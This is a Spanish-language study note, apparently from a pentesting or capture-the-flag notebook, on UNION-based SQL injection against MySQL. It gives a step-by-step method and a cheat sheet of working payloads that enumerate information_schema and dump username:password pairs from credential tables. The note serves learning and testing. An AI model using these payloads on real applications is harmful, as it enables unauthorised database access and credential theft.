---
tags:
  - webapp
  - sqli
  - union
---
## Conceptos Clave (TL;DR)

* La **Union Injection** aprovecha `UNION SELECT` para volcar datos de otras tablas/bases de datos en la respuesta visible de la aplicación.
* El flujo estándar es: contar columnas → localizar columnas visibles → enumerar metadatos (`information_schema`) → extraer datos objetivo.
* La base de datos `information_schema` contiene el catálogo: tablas (`SCHEMATA`, `TABLES`, `COLUMNS`) con los nombres de todas las BBDD, tablas y columnas.
* Funciones útiles de contexto: `database()`, `version()`, `user()`, `@@version`, y `GROUP_CONCAT()` para condensar múltiples filas en una.

## Herramientas Clave

* **Burp Repeater**: Para iterar payloads cómodamente.
* **Cliente mysql**: Para validar sintaxis.

## Metodología Paso a Paso

### Fase 1: Preparar el UNION
Con el número de columnas y las posiciones visibles ya conocidas, montar `UNION SELECT` con NULLs/marcadores en las no visibles.

### Fase 2: Enumerar el esquema
Consultar `information_schema.schemata` (bases de datos), luego `information_schema.tables` (tablas de la BD objetivo) y `information_schema.columns` (columnas de la tabla objetivo).

### Fase 3: Volcar datos
Seleccionar las columnas de interés de la tabla objetivo (credenciales, flags) y concatenarlas si es necesario.

## Cheat Sheet de Comandos

```sql
-- INFORMACIÓN DE CONTEXTO
' UNION SELECT 1,database(),version()-- -
' UNION SELECT 1,user(),@@version-- -

-- ENUMERAR BASES DE DATOS
' UNION SELECT 1,schema_name,3 FROM information_schema.schemata-- -

-- ENUMERAR TABLAS DE UNA BD
' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema='dev'-- -

-- ENUMERAR COLUMNAS DE UNA TABLA
' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='credentials'-- -

-- VOLCAR DATOS (concatenando usuario:contraseña)
' UNION SELECT 1,username,password FROM dev.credentials-- -
' UNION SELECT 1,GROUP_CONCAT(username,':',password SEPARATOR '<br>'),3 FROM credentials-- -
```

## "Gotchas" y Troubleshooting

* **GROUP_CONCAT**: Si solo hay una columna visible y muchas filas, `GROUP_CONCAT()` las junta todas en un único valor para que no se pierda ninguna.
* **Prefijo de base de datos**: Si la tabla está en otra BD, referenciarla como `basedatos.tabla` (`dev.credentials`).
* **CONCAT con NULL**: `CONCAT(a,NULL)` devuelve NULL; usar `CONCAT_WS(':',a,b)` o `GROUP_CONCAT` para evitar perder datos.
* **Filtrar BBDD por defecto**: Al enumerar, ignorar `information_schema`, `mysql`, `performance_schema`, `sys` para centrarse en las bases de datos de la aplicación.
